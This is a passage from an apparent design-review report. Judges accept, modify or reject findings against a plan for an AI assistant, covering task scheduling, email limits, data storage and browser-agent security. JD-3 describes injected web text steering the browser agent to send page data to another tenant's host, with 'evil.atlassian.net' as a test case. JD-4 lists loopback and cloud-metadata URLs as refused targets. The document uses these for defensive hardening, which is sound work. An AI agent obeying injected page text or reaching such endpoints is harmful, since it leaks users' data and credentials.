- What I checked: main `src/workers/agent/index.ts:52-84` runs `syncDueAssistantSources` + `syncDueUrlSources` from `setInterval` every `SOURCES_SWEEP_MINUTES` (20-min budget). D20 puts it under a `worker:timer` lease; 1878 has `cron_sweep` absorb it; the tick's only sweep row is `legacy_cron`, self-host only (8182).
- Reasoning: on the cloud a second timer stays beside the tick, against T10's one scheduler.
- Fix to apply: add tick row "`sources_sweep`: due sources and links through `isSourceDue`, same 20-minute budget | Sources (WP16) | the worker's knowledge timer"; WP31's Modify list removes the `setInterval` from `src/workers/agent/index.ts`.


#### JC-32: T20 gates three task-starting paths; at least five more exist

Covers: from F-P2B-14

- Verdict: ACCEPT
- Severity (judged): low
- Category: consistency
- Plan location: T20 (8011); entries 8219-8220; AC34.7 (8371); WP37 routers (8497).
- What I checked: T20 names `task_create`, promotion, routines; "Chase if no reply" (8219), "From your sources" Remind/Chase (8220), `acceptPlan`, `retryTask` and the tasks router also create or schedule tasks.
- Reasoning: UI paths would create rows that wait silently without the worker.
- Fix to apply: put the flag-and-heartbeat check inside WP30's `createTask`/`createTaskOccurrence` (typed `PRECONDITION_FAILED`, "Background tasks are paused until the background worker is back") and add the button paths to AC34.7.


#### JC-33: "Exactly one Done" has no dedupe record before WP38

Covers: from F-P2B-15

- Verdict: ACCEPT
- Severity (judged): low
- Category: reliability
- Plan location: AC34.4 (8368); notification table (8250-8258); fallback (8260).
- What I checked: dedupe keys live on WP38's `Notification.dedupeKey`; "Until WP38 is merged, the engine falls back to the M2 path".
- Reasoning: the fallback is at most once, not exactly once.
- Fix to apply: AC34.4 "at most one Done before WP38; exactly one with the outbox (WP38)".


#### JC-34: The 50-a-day mailbox knob cannot protect the shared Resend free plan (100 a day, inbound included)

Covers: from F-P2C-4

- Verdict: ACCEPT
- Severity (judged): low
- Category: reliability
- Plan location: fair share (8609); 11.5.5 (8644); Q26 (10948).
- What I checked: https://resend.com/pricing: "The Free plan is limited to 100 emails per day", 3,000 a month, "Each received email counts towards your transactional emails quota"; Pro $20/mo has "No daily email limit".
- Reasoning: two active mailboxes exhaust the day and block verification and reset mail, which C8 makes sign-in depend on.
- Fix to apply: 8609: "an account-wide daily reserve for auth mail (30 on the free plan) is taken first; third-party sends per mailbox are capped at 10 a day on the free plan"; Q26 adds "a paid Resend plan before the mailbox opens beyond the owner".


#### JC-35: Auto-replies from the user's own address count as owner mail; the assistant's mail carries no auto-generated header

Covers: from F-P2C-5

- Verdict: ACCEPT
- Severity (judged): low
- Category: reliability
- Plan location: 11.5.6 step 2 and Replies (8656, 8660); `EmailProvider.send` (8644).
- What I checked: classification reads sender, authentication and thread only; no `Auto-Submitted`/`Precedence` handling; RFC 3834 (§2: do not respond to `Auto-Submitted` other than `no`).
- Reasoning: bounded loops that cost a model turn and quota per round.
- Fix to apply: step 2 add "mail with `Auto-Submitted` other than `no`, `Precedence: bulk|list|auto_reply` or `X-Auto-Response-Suppress` is `ignored` (counted, no reply)"; Replies add "every send from the assistant address sets `Auto-Submitted: auto-generated` and `X-Auto-Response-Suppress: All`".


#### JC-36: Resend's idempotency contract is documented; the UNVERIFIED note can go, with a 24 h limit

Covers: from F-P2C-6

- Verdict: ACCEPT-MODIFIED (adds the 24 h window the reviewer's fix omits)
- Severity (judged): info
- Category: feasibility
- Plan location: Replies (8660); C3 (8541).
- What I checked: https://resend.com/docs/dashboard/emails/idempotency-keys: same key and payload "will give the same response, without actually sending the email again"; different payload → 409 `invalid_idempotent_request`; "Idempotency keys are kept in the system for 24 hours".
- Reasoning: a retry reconciles an `unknown` only inside 24 h; after that it would send again.
- Fix to apply: replace the UNVERIFIED sentence at 8660 with the two behaviours and the URL, and: "the verifier may resolve an `unknown` by retrying with `act_<actionId>` only within 24 h of the first attempt; after that it stays `unknown`; a 409 on retry is `failed_definite('payload_changed')`". Keep the contract test as the gate.


#### JC-37: `payloadEnc` "slipped in" as a new Neon copy of channel text

Covers: from F-P2C-6b

- Verdict: REJECT
- Severity (judged): n/a (reviewer: low)
- Category: correctness (storage rule)
- Plan location: C1 (8539); 11.7 "What expires" (9721); 11.6.6 retention (9266); 11.7.7 `InboundEvent.payloadEnc` row.
- What I checked: 9721 names it ("`InboundEvent.payloadEnc` (a transient copy, nulled once its `Message` row exists, the event is ignored, or at 24 h)"); 9266 repeats it; 11.7.7 lists it with its AAD. 11.5.0's "ids only" describes main today, which is true (`prisma/schema.prisma:520-534`).
- Reasoning: already declared in the plan's retention and encryption inventories; it is the text that becomes the `Message` row (an existing exception). The "24 h timer without a worker" concern is covered by JC-13.
- Fix to apply: none.


#### JC-38: "The sign-in email (verified)" becomes an identity without 11.5.5's verification rule

Covers: from F-P2C-7

- Verdict: ACCEPT
- Severity (judged): low
- Category: consistency (security-adjacent)
- Plan location: 11.5.3 table email row (8617); 11.5.5 eligibility (8647).
- What I checked: 8617 "The sign-in email (verified) … become `active` automatically"; 8647 "`User.emailVerified` alone never admits a password account … the pre-account-takeover path can set it".
- Reasoning: an identity that can confirm by email should use the same verification test.
- Fix to apply: 8617 "The sign-in email once it passes 11.5.5's rule (Google-asserted, or `emailVerifiedViaLinkAt` set) and the connected Gmail profile addresses become `active`; any other address needs the `email` link code".


#### JC-39: WhatsApp cost counters should read Meta's `pricing.category`

Covers: from F-P2C-8

- Verdict: ACCEPT-MODIFIED (the free-tier exclusion rests on the pricing page, not the AI-providers page)
- Severity (judged): low
- Category: correctness
- Plan location: cost visibility (8694); C12 (8550); WP43 usage (9015).
- What I checked: AI-providers page: charges per delivered service message in covered markets; Brazil billed; webhooks show `"category": "general_purpose_ai"`, analytics `AI_BOT`; it does not mention the free tier. Pricing page: 1,000 free service messages per number per month from 2026-10-01, and "Pricing updates for service messages launching October 1, 2026 do not apply to AI Providers".
- Reasoning: a counter of "service messages against the 1,000 free ones" misreports AI-provider billing.
- Fix to apply: 8694: "count delivered messages by the `statuses[].pricing.category` of Meta's status webhooks (`service`, `utility`, `general_purpose_ai`, …); Settings shows `general_purpose_ai` as 'billed by Meta in covered markets'; whether the 1,000 free tier covers it is UNVERIFIED (the October 2026 service changes 'do not apply to AI Providers')".


#### JC-40: The owner budget variable is `_DAY` in 11.6 and `_MONTH` in 6.x and 7.11

Covers: from F-P2D-8

- Verdict: ACCEPT
- Severity (judged): low
- Category: consistency
- Plan location: 3348, 3891 vs 7281, 7460, 9276, 9358, 9688, 10840, 10863, 10895, 10922.
- What I checked: `grep -n HOUSE_BUDGET_USD_TOTAL_` shows `_MONTH` only at 3348 and 3891, `_DAY` everywhere else.
- Reasoning: readiness would check one name and the owner set the other.
- Fix to apply: 3348 and 3891 → `HOUSE_BUDGET_USD_TOTAL_DAY`.


#### JC-41: "Export covers everything" omits the HydraDB-only corpora

Covers: from F-P2D-9

- Verdict: ACCEPT
- Severity (judged): low
- Category: correctness
- Plan location: decision 14 (9094); export (9268); parts (9657); `export-memory.ts` (7453).
- What I checked: the parts are Postgres rows plus memory text by id; Sources text (`asrc_*`), activity (`act_*`) and file originals live only in HydraDB and have no part; main has `hydraKnowledgeDownloadUrl` (`src/server/clients/hydradb.ts`).
- Reasoning: the privacy copy would promise more than the file holds.
- Fix to apply: 9268 add "From HydraDB the export carries memory text by id and uploaded files as 10-minute links (`hydraKnowledgeDownloadUrl`); Sources records, activity and turn documents are not exported (they are re-derivable from the providers and the conversations)"; decision 14 "Export covers every Postgres category and memory text".


#### JC-42: `RunSurface` has no `voice`

Covers: from F-P2E-8

- Verdict: ACCEPT
- Severity (judged): low
- Category: consistency
- Plan location: 11.7.2 (9774-9783); M10 (10661); `ActionOrigin` (9819); 8.7 (4348); 11.11 (10908).
- What I checked: the enum lists `web telegram whatsapp email cron worker task browser`; `ActionOrigin` already has `voice`; `AgentRun.surface` is non-null (10151).
- Reasoning: a voice turn proposing a write has no surface.
- Fix to apply: add `voice` to `RunSurface` (9783) and "voice" to 10908's list.


#### JC-43: `IntegrationAccount.authKind` and `credentialEnc` differ between 11.6 and 11.7.4

Covers: from F-P2E-9

- Verdict: ACCEPT
- Severity (judged): low
- Category: consistency
- Plan location: 9426-9427 vs 10382-10383.
- What I checked: 9426 `none | headers | oauth | apikey` (header map, as `McpServer.headers`); 10382 `none | bearer | oauth | apikey` ("bearer token").
- Reasoning: the MCP migration would lose arbitrary header maps.
- Fix to apply: 10382-10383 use 11.6's values and "the header map (as `McpServer.headers`), OAuth tokens and client info, or an API key".


#### JC-44: Kill switches vs the planned vacation auto-off are unresolved

Covers: from F-P2E-10

- Verdict: ACCEPT
- Severity (judged): low
- Category: consistency
- Plan location: table R (10745, 10748, 10757, 10758); M12 (10663); 10648.
- What I checked: `ASSISTANT_VACATION_ENABLED=false` lets the auto-off run; `ASSISTANT_BRIEF_ENABLED=false` stops "executor claim of any operation"; `sendsPausedAt` "stops every operation of table L"; nothing reconciles them.
- Reasoning: incident behaviour would be decided by check order.
- Fix to apply: add to the rows at 10745, 10757 and 10758: "except the planned vacation auto-off (M12), which still runs because it only ends a setting the user confirmed".


#### JC-45: Q26 overlaps Q56; the two "no work package" lists disagree

Covers: from F-P2E-13, parts a and c; part b merged into JC-1

- Verdict: ACCEPT
- Severity (judged): low
- Category: consistency
- Plan location: Q26 (10948), Q56 (13835); 11.12 (10940) vs 12.11 (13270-13276).
- What I checked: Q26 asks the domain for `ASSISTANT_EMAIL_DOMAIN`/`AUTH_EMAIL_FROM`; Q56 asks the cloud's domain; "a private-target check for Docs and Drive writes" is only in 11.12; "a per-toolkit owner override" and "R5 deletions through toolkits" only in 12.11.
- Reasoning: the owner is asked twice; Q54 relies on one list.
- Fix to apply: Q26 "the domain follows Q56; this question is the Resend plan"; make 12.11 the owner of the unscheduled list, add the private-target check to it, and replace 11.12's list with "see 12.11".


#### JC-46: The task-thread link is stored twice; the `TaskEvent` key dedupes tool calls only

Covers: from F-P2E-15

- Verdict: ACCEPT
- Severity (judged): info
- Category: reliability
- Plan location: 9882 (`Conversation.taskId @unique`), 10034 (`Task.conversationId @unique`), 10111 (`@@unique([runId, toolCallId, type])`).
- What I checked: both columns exist with no relation; `runId` and `toolCallId` are nullable, so Postgres treats NULL rows as distinct.
- Reasoning: day-one implementer questions.
- Fix to apply: drop `Task.conversationId` (keep `Conversation.taskId`); note at 10111 "dedupes tool-call events; transitions are serialised by `version`".

**Findings in Judge C's reviewer files merged into other judges' clusters:**
- F-P2A-5: parts a (triage, WP36, AC39.6) → Judge B triage/sorting consent; part b (WP37 vs the Bot Office) and part d (`office_bot` corpus for WP52) → Judge B Bot Office surfacing/deletion; part c → JC-31.
- F-P2A-6: line numbers → Judge B line drift; anchor part → JC-26.
- F-P2B-3 → Judge B Bot Office surfacing. F-P2B-4 → Judge B `CronJob.kind`. F-P2B-16: line numbers → Judge B line drift; anchor part → JC-26.
- F-P2C-9 → Judge B line drift.
- F-P2D-4 → Judge B Office tables in RLS and deletion. F-P2D-5 part a (smoke break as an unlisted owner-funded path with a Gmail send) → Judge A smoke-break; part b → JC-16.
- F-P2E-5 → Judge B Office tables in RLS and deletion. F-P2E-11 → Judge B triage (evals/triage). F-P2E-12: part a → JC-26; part b → Judge B line drift; part c → JC-20; part d (sorting consent in the `providerConsent` fold) → Judge B sorting consent.
- Within my files: F-P2D-2, F-P2E-1, F-P2E-13b → JC-1; F-P2E-2 → JC-6; F-P2E-4 → JC-11; F-P2E-14 → JC-13.


### Judge D: Phase 3 browser and events, the data model, feasibility and the storage rule


#### JD-1: Storage rule, content in Neon: canonical inventory and fixes

Covers: from F-P3A-3, F-DATA-12; merged: F-ARCH2-3, F-P1C-11, F-P2C-6b, F-P2B-7, F-P2E-4, F-CORE-5 (storage part), F-DATA-1 and F-P2E-5 (storage sub-point only), data.md content-column inventory

- Verdict: ACCEPT-MODIFIED
- Severity (judged): medium
- Category: correctness (storage rule) / consistency / privacy
- Plan location: 5.4.3 line 2132; 8.1 lines 4061-4064; 8.3 line 4249; 8.8 lines 4386-4405; 10.8 line 6054; 11.7 line 9719; 11.7.4 lines 10007-10071, 10429-10452; 11.7.7 line 10613; 12.3.3 line 11253; 12.3.9 line 11338; 12.3.10 line 11363; 12.6 line 12569; 12.6.4 lines 12789-12804; 5.5.8 line 3017.
- What I checked: CLAUDE.md (main-snapshot line 19): Neon is the operational store "users, sessions, conversations, messages, jobs..."; the prohibition is "Never write memory or knowledge _content_ into Neon ... There is no Neon copy of memories". Schema at bb9c90c: `Message.content Json` (`prisma/schema.prisma:614-635`) persists full tool outputs (`agent/step-parts.ts:18-31`, written by `agent/setup.ts:649-656`); `Conversation.lastCompactionSummary` (`:580`) and `ComposioClawInstance.lastCompactionSummary` (`:175`) replayed by `setup.ts:469`; `CronRun.resultText` 500 chars (`:698`, `run-single-job.ts:47,546`), read by `settings/_components/cron-run-history.tsx:110-112`, `office/app-bots.ts:248`, `office/smoke-break/context.ts:147-172`; `RadarAction.payload Json` (`:1308`) holding `to/subject/body` (`radar/action-payloads.ts:60-65`); `OfficeSmokeBreak.transcript/ideas/notes` (`:1410-1435`, comment "Content lives here because the user reads it back on the Office page; HydraDB gets a copy as knowledge"); `OfficeFeed.snapshot` (`:1382-1408`, "operational status, not knowledge"); `GeneratedImage.data Bytes` (`:235-246`, "Stored in the DB because the serverless filesystem is read-only", `:231-234`); `assistant_source_record.title/url` (`:427-428`). HydraDB already returns an uploaded original by presigned link: `hydraKnowledgeDownloadUrl` (`src/server/clients/hydradb.ts:725-744`). Plan text at every line listed above. `AutoSendRule` stores `recipientHashes String[]` (12873). E3 rule (13077): a browser run "writes no memory item and no `turn_*` document (AC62.4)". Neon pricing (https://neon.com/pricing, fetched): Free "1 GB/project", paid storage $0.35/GB-month; Neon Object Storage exists but is in beta (neon.com/docs/storage/overview via search).
- Reasoning: No column the plan proposes holds memory or knowledge content as a source of truth; every content column is transcript, outbound, execution-state, transient or audit data, which CLAUDE.md allows and main already does (`Message.content` holds whole mail bodies today). The real defects are four: (1) the plan states the rule two incompatible ways ("Content never goes in Neon", 2132, vs the exceptions it declares at 4063/6054/9719/12569) and its inventories omit main's existing content columns; (2) the one actual contradiction: a browser download the user saves to knowledge is ingested into HydraDB (11253, AC62.6 at 11444) while the same bytes stay in `BrowserArtifact.dataEnc`, i.e. a Neon copy of a knowledge document; (3) unbounded content columns (`Task.resultSummary`, per-burst `checkpointEnc`, screenshot count and size, per-instance artifact total); (4) 8.3/8.8/5.5.8 describe `BrowserTask` and `Task` as content-free or redacted while 11.7.4 stores plaintext goals and 4,000-character tainted summaries.

Canonical table (every content-bearing Neon column, existing and proposed):

| Plan lines | Column | What it holds | Justification given | Verdict |
|---|---|---|---|---|
| 4063, 4386 | `Message.content` (main `:614-635`) | Transcript incl. full tool outputs (mail bodies, pages) | CLAUDE.md lists messages as operational | Acceptable: the baseline exception |
| none | `Conversation.lastCompactionSummary` (`:580`), `ComposioClawInstance.lastCompactionSummary` (`:175`) | Compaction summary replayed into context | not inventoried | Acceptable (transcript-class state); list it |
| none (F-P1C-11) | `CronRun.resultText` (`:698`) | First 500 chars of each scheduled reply, brief included | not inventoried | Acceptable; list it. Do not null it for brief runs: three readers depend on it (above) |
| 4081, 4390 | `radar_action.payload` (`:1308`) | Outbound Radar drafts, plaintext | D15, D35 | Acceptable (outbound class, Radar's own rule) |
| D35 | `radar_signal.postText`, `commentText` and other `radar_*` text | Radar team dataset, mirrored to HydraDB | D35 | Acceptable, outside the Assistant plan |
| none (F-CORE-5, F-DATA-1, F-P2E-5) | `office_smoke_break.transcript`, `ideas`, `notes` (`:1410-1435`) | Model conversation and ideas, HydraDB copy as `smoke_<id>` | main's comment `:1406-1409` | Acceptable as a transcript-class exception; must be listed (consent and taint: Judge A; RLS/deletion: Judge B) |
| none | `office_feed.snapshot` (`:1382-1408`) | Latest pushed bot status | main's comment | Acceptable (latest snapshot only) |
| none | `GeneratedImage.data Bytes` (`:235-246`) | Agent-generated images | read-only serverless filesystem | Acceptable; the precedent for binaries in Postgres |
| 4062, 6054 | `assistant_source_record.title`, `url` (`:427-428`) | Mail subjects, event titles, links | plan flags it and settles it in WP1/WP15 | Already handled by the plan |
| 4063, 6054, 2926 | `AssistantAction.snapshotEnc` (M2, `enc:v2`) | The approved outbound message; from Phase 2 every operation's arguments | D15/D17: send exactly what the user saw | Acceptable (outbound; `radar_action.payload` precedent, encrypted and hash-bound); contradicts only line 2132's wording |
| 6054, 2413, 4380 | `MemoryEntityHandle.addressEnc` (only if WP1 fails) | Normalized email address | owner Q10; "contact data, not memory content" | Acceptable, declared and conditional |
| 4064, 4399, 9721 | `InboundEvent.payloadEnc` (Phase 2) | Telegram text / WhatsApp body until the `Message` row exists (24 h) | declared transient duplicate | Acceptable and already declared: F-P2C-6b's "new class" claim is REJECTED (its 24 h-timer-on-Hobby point belongs with F-P2C-2) |
| 9719, 10015, 10035, 10040 | `Task.instructions`, `plan`, `resultSummary` | User's words, plan, result text | "same class as `Message.content`" | Acceptable class; defect: `resultSummary` unbounded. No encryption needed: the same text is delivered as the Done message (a plaintext `Message`), so F-P2B-7's `resultSummaryEnc` buys nothing |
| 8039, 10613 | `Task.checkpointEnc` | Promotion digest of up to 12,000 chars of tool outputs; per-burst state with no cap | "execution state" | Acceptable class (a derived copy of outputs already in the task conversation's `Message` rows); defects: no cap on per-burst checkpoints, kept after the task ends |
| 10125-10126 | `Waitpoint.prompt`, `options` (plaintext), `answerEnc` | Model question, user answer | transcript-class | Acceptable (the question is also a thread message) |
| 11.7.4, 12.6.3 | `TaskStep.title`, `verifierNote` (160), `Notification.title`, `body`, `SchedulingPreferences.notes` (1,000) | Short labels, user-typed notes | declared | Acceptable |
| 10438, 10446, 3017, 4249, 4401 | `BrowserTask.goal`, `resultSummary` (≤4,000, tainted) | User's goal; page-derived summary | 10438 "transcript-class (8.1)" | Acceptable class; 8.3 ("goal hash ... redacted"), 8.8 ("Content-free or redacted") and 5.5.8 ("short redacted summary") misdescribe it. F-ARCH2-3's "send it to HydraDB" is REJECTED: E3 (13077) forbids browser runs writing memory or `turn_*` documents |
| 11399, 12787 | `BrowserStep.detailEnc` | Encrypted page-text labels of the journal | audit (BA14) | Acceptable |
| 11253, 11338, 11399, 12799, 13006 | `BrowserArtifact.dataEnc Bytes` | Masked screenshots at every ask/submit/handoff/finish (no count or size cap) and downloads ≤4 MB, kept forever | "page text is operational audit data" (11363) | Acceptable as a declared audit-artifact exception only with caps and a quota (GeneratedImage precedent). Real contradiction: after "Save to knowledge" the bytes stay in Neon. p3a's "screenshots into HydraDB `app_knowledge`" is REJECTED (would put tainted portal screenshots into `hydra_search`, against E3/AC62.4); auto-ingesting unsaved downloads into HydraDB is REJECTED for the same reason |
| 12873, 4405 | `AutoSendRule.recipientHashes`, `domain` | Hashes and a domain | 8.8 "Recipients as sha256" | Acceptable; see JD-2 |
| 2190 | Redis profile card / style guide (24 h) | Cached memory content | declared; CLAUDE.md edit promised (5663) | Acceptable (not Neon) |

- Fix to apply:
  1. Line 2132: replace "Content never goes in Neon." with "Memory and knowledge content never goes in Neon; the only content Neon holds is the classes 8.1 lists under 'Content in Neon'."
  2. 8.1, replace the row at line 4063 with: "| **Content in Neon is limited to five classes; everything else is ids, hashes, counters, states and secrets.** (1) Transcript: `Message.content` with tool outputs, the compaction summaries (`Conversation.lastCompactionSummary`, `ComposioClawInstance.lastCompactionSummary`), `CronRun.resultText` (500 characters) and main's `office_smoke_break.transcript`, `ideas`, `notes` (`70524d0`). (2) Outbound: `radar_action.payload` (D35) and, from M2, `AssistantAction.snapshotEnc` (`enc:v2`). (3) Execution state, from Phase 2: `Task.instructions`, `plan`, `resultSummary` (at most 4,000 characters), `checkpointEnc` (`enc:v2`, at most 12,000 characters, nulled when the task reaches `done`, `failed` or `cancelled` once WP32 has written its episode), `Waitpoint.prompt`, `options`, `answerEnc`, `TaskStep.title`, `verifierNote`, `Notification.title`, `body`, `BrowserTask.goal` and `resultSummary` (at most 4,000 characters, tainted). (4) Transient copies: `InboundEvent.payloadEnc` (24 h). (5) Audit artifacts, from Phase 3: `BrowserStep.detailEnc` and `BrowserArtifact.dataEnc` (`enc:v2`; screenshots JPEG at most 300 KB and at most 12 per browser step; downloads at most 4 MB; at most `BROWSER_ARTIFACT_QUOTA_MB` (500) per instance, past which new downloads are refused with the reason and nothing is deleted), on the `GeneratedImage.data` precedent (`prisma/schema.prisma:231-246`). A download saved to knowledge moves to HydraDB and its `dataEnc` is cleared. Contact handles (`MemoryEntityHandle.addressEnc`, only if WP1 fails) and user-typed settings (`SchedulingPreferences.notes`) are configuration, not content. | CLAUDE.md forbids memory and knowledge content in Neon, not transcripts or audit records; naming the classes keeps a new column from slipping in unlisted (D8) |"
  3. 12.3.3 line 11253, after "through the existing upload path,": "then clears `dataEnc` once HydraDB confirms the upsert; the task card links the original through `hydraKnowledgeDownloadUrl` (`src/server/clients/hydradb.ts:725-744`) and the row keeps `knowledgeSourceId`". Same clause in AC62.6 (11444): "and `dataEnc` is null afterwards". 12.6.4 `BrowserArtifact` (12789-12804) and 12.3.10 (11397-11401): `dataEnc Bytes?` (null once saved to knowledge) and `knowledgeSourceId String?`. 12.6 line 12569: append "and its `BrowserArtifact.dataEnc` is cleared".
  4. 12.3.9 line 11338: append "JPEG at most 300 KB, at most 12 per browser step"; 12.3.10 line 11363: replace "page text is operational audit data" with "screenshots, downloads and step labels are audit artifacts of the run (8.1, class 5), encrypted and capped". Add `BROWSER_ARTIFACT_QUOTA_MB` (500) to WP62's env list and the 12.9 configuration table.
  5. 11.7.4 line 10040: `resultSummary String? // at most 4,000 characters, tainted when any input was`; WP32's `task-checkpoint.schema.ts` caps a checkpoint at 12,000 characters; 11.7 line 9721 ("What expires") add "`Task.checkpointEnc` is nulled when the task ends, after WP32 writes its episode (a transient duplicate under 8.1)".
  6. 8.3 line 4249: "goal hash, status, redacted result summary" -> "`goal` and a tainted `resultSummary` of at most 4,000 characters (transcript-class), status"; 5.5.8 line 3017: "a short redacted summary" -> "a tainted summary of at most 4,000 characters"; 8.8 line 4396: "`Task.checkpoint` and `Waitpoint.answerEnc` `enc:v2`" -> "`instructions`, `plan`, `resultSummary` plaintext (transcript-class); `checkpointEnc` and `Waitpoint.answerEnc` `enc:v2`"; 8.8 line 4401: move `BrowserTask` out of that row into its own row "User delete | goal and tainted summary, plaintext, transcript-class"; add 8.8 rows for `office_smoke_break` ("existing (`70524d0`) | User delete | transcript and ideas, plaintext") and `CronRun.resultText` ("existing | with its job | 500-character reply snippet").
  7. 3.6 line 670 ("Neon side"): append "`office_smoke_break` holds whole smoke-break transcripts and ideas (main's own content exception, `prisma/schema.prisma:1406-1435`), and `CronRun.resultText` keeps 500 characters of every scheduled reply."
  8. WP list at line 5663 (CLAUDE.md edits): add "one sentence in the Storage split paragraph naming the content-in-Neon classes of 8.1".
  9. Owner decision: keep browser artifacts as encrypted `Bytes` in Postgres with the caps above (default), or add an S3-compatible object store (new dependency; Neon Object Storage is in beta, Compose would need MinIO)?


#### JD-2: Auto-send rule recipients are hashes, not addresses; use the instance-keyed HMAC

Covers: from F-ARCH2-4

- Verdict: ACCEPT-MODIFIED
- Severity (judged): low
- Category: privacy / consistency
- Plan location: 5.5.6 line 2990; 5.4.8 line 2413; 12.6.4 lines 12868-12895; 8.8 line 4405; 10.8/8.8 line 4390 ("recipients as sha256").
- What I checked: 12.6.4 stores `recipientHashes String[] // contact: the addresses; thread: the participants at creation` (12873); 8.8 says "Recipients as sha256" (4405); 2413 promises "no plaintext address is stored anywhere in Postgres" using the tenant-bound HMAC of `MemoryEntityHandle`.
- Reasoning: The claim that rules store plaintext addresses is false for the authoritative schema; 5.5.6's "exact addresses" describes matching, not storage. What remains true: an unkeyed sha256 of an email address is reversible by guessing, so it is weaker than the instance-bound HMAC the memory design already uses.
- Fix to apply: line 2990 "a contact (exact addresses)" -> "a contact (exact addresses, stored only as hashes, 12.6.4)"; 12873 comment and 8.8 lines 4390, 4405: "sha256" -> "the instance-bound HMAC of 5.4.8 (`MEMORY_HANDLE_KEYS`)".


#### JD-3: Subdomain matching inside an allowed domain lets injected text address another tenant of the same host

Covers: from F-P3A-1

- Verdict: ACCEPT-MODIFIED
- Severity (judged): medium
- Category: security
- Plan location: 12.3.1 BA4 line 11200; 12.3.4 lines 11261-11262; AC61.2 line 11433.
- What I checked: BA4 accepts shared-hosting suffixes "(`github.io`, `vercel.app`, `notion.site` and others)" only as exact hosts, a hand list. Browserbase (https://docs.browserbase.com/platform/browser/security/allowed-domains, fetched): listing `example.com` permits "`www.example.com`, `a.b.example.com`, and any other subdomain"; the feature is "experimental". The Public Suffix List's private section contains `github.io`, `vercel.app`, `notion.site`, `pages.dev`, `myshopify.com`, `webflow.io` but not `atlassian.net`, `zendesk.com` or `substack.com` (publicsuffix.org list, grepped). The `browser_goto` rule (11262) allows any query whose values appear on the current page.
- Reasoning: A PSL-based list would still miss common per-tenant SaaS hosts, so "exact host unless opted in" is the only rule that closes it; the query rule protects data from outside the page but not page data sent to a sibling tenant.
- Fix to apply: In BA4 (11200) replace "Shared-hosting suffixes ... are accepted only as exact hosts" with "Our step policy matches an entry as an exact host (plus `www.`); 'include subdomains' is a per-entry opt-in, refused for any suffix in the Public Suffix List's private section (vendored as data, no dependency). Browserbase's subdomain-matching `allowedDomains` is a backstop only." In 11262 append: "and always ask once when the target host differs from the current page's host and the query carries a value read from the page". Add `evil.atlassian.net` with an `acme.atlassian.net` entry to AC61.2's refused cases.


#### JD-4: The local egress proxy does not see Chrome's implicit loopback and link-local bypass

Covers: from F-P3A-2

- Verdict: ACCEPT
- Severity (judged): medium
- Category: security
- Plan location: 12.3.7 lines 11319-11322; AC65.5 line 11466.
- What I checked: https://chromium.googlesource.com/chromium/src/+/HEAD/net/docs/proxy.md (fetched): "Requests to certain hosts will not be sent through a proxy", covering `localhost`, `*.localhost`, `[::1]`, `127.0.0.1/8`, `169.254/16`, `[FE80::]/10`; `<-loopback>` subtracts them; "Beware of the security implications to proxying localhost". The plan launches Chrome with `--remote-debugging-address=127.0.0.1` (11319) and states "Page scripts therefore cannot reach the home network, Postgres or Redis" (11321).
- Reasoning: The statement and AC65.5 hold for LAN addresses but not for loopback/link-local, which Chrome sends directly; the session's own CDP port is on loopback.
- Fix to apply: 11321: add "Chrome is launched with `--proxy-bypass-list=<-loopback>` so loopback and link-local requests also reach the proxy; CDP listens on a per-session port bound to the worker and its `/json` endpoints are checked in WP66; WebRTC is restricted to proxied transports (flag spelling UNVERIFIED, settled in WP66)." AC65.5: add `http://127.0.0.1:<cdpPort>/json`, `http://localhost:5432/` and `http://169.254.169.254/` to the refused cases.


#### JD-5: Step policy has no precedence between "control present, R0 allow" and "control the tables cannot place, ask"

Covers: from F-P3A-4

- Verdict: ACCEPT
- Severity (judged): medium
- Category: security
- Plan location: 12.3.4 lines 11261 and 11272; 12.3.3 line 11248 (`browser_act` "runs one candidate (click, select, scroll)"); 12.3.14 line 11656.
- What I checked: the two rows quoted exist as stated; `classifyStep` inputs (11257) read form method/action and labels; nothing defines which class a handler-driven `<button>` with no form falls into; 11656 lists "a GET link that acts" as residual risk.
- Reasoning: A same-origin JS button labelled "Archive" or "Mark as paid" matches both rows; the text leaves default-allow vs default-ask to the implementer, which in full send decides whether a write runs with no preview.
- Fix to apply: Replace row 11261 with "Follow an `<a href>` link in the current observation whose path and query carry no action word (delete, remove, cancel, unsubscribe, logout, confirm, accept, approve, pay, send), or use a non-mutating widget (tab, pagination, expand, sort, filter, scroll, a select without submit); the main frame stays inside `allowedDomains` | R0 | allow; tainted". Add above row 11272: "Every `<button>`, `[role=button]`, `type=submit` or click-handler element the rows above do not place is `unclassified`; `browser_act` refuses R3+ candidates and points the model to `browser_submit`." Add these cases to WP62's fixture table.


#### JD-6: "One browser session per instance" is not enforced while a task is parked

Covers: from F-P3A-5

- Verdict: ACCEPT
- Severity (judged): low
- Category: reliability
- Plan location: 12.3.9 line 11350; 12.3.10 line 11387; WP50 index lines 9547, 10569; 12.3.5 step 2 (submit hold, 5 min); 12.3.6 (takeover idle 10 min).
- What I checked: the partial unique index covers `status = 'running'` only; Phase 3 adds `needs_user | waiting_on_action` (11387, 12603), during which the session is kept alive (submit hold, takeover) while the queue slot is free for the executor job.
- Reasoning: A second task can start a second session during a hold; the BA15 cost bound and Browserbase Free's 3-concurrent limit assume one.
- Fix to apply: In 11387 and 12.6.4 extend the index: `... WHERE status IN ('running','needs_user','waiting_on_action')`; keep 11350's wording.


#### JD-7: `persist: false` task sessions can leave a stale login on sites that rotate tokens

Covers: from F-P3A-6

- Verdict: ACCEPT-MODIFIED
- Severity (judged): low
- Category: reliability
- Plan location: 12.3.1 BA5 line 11201; 12.3.14 table lines 11654-11670.
- What I checked: https://docs.browserbase.com/features/contexts (fetched): `persist: false` "prevents changes from being saved to the Context"; "Websites can invalidate sessions server-side"; contexts can hold stale data.
- Reasoning: The risk is real but its size is unmeasured, and BA5's "a model-driven session never rewrites the stored login state" is a deliberate safety choice; changing it needs the measurement first.
- Fix to apply: Add a 12.3.14 risk row: "Sites that rotate session cookies on use log the stored context out after each `persist: false` task | Medium / medium | Measured on the 5 real sites of the golden set in WP60's spike; if it bites, a per-profile 'Save session changes' switch (off by default) persists task sessions that ended with no policy event". Add item (l) to the WP60 spike list (11476).


#### JD-8: Browserbase Free-plan limits are not reflected in the session parameters

Covers: from F-P3A-7; merged: F-FEAS-4

- Verdict: ACCEPT-MODIFIED
- Severity (judged): low
- Category: feasibility
- Plan location: 12.3.2 lines 11219, 11227; 12.3.3 line 11238; BA15 line 11211; WP60 interface lines 11484-11491.
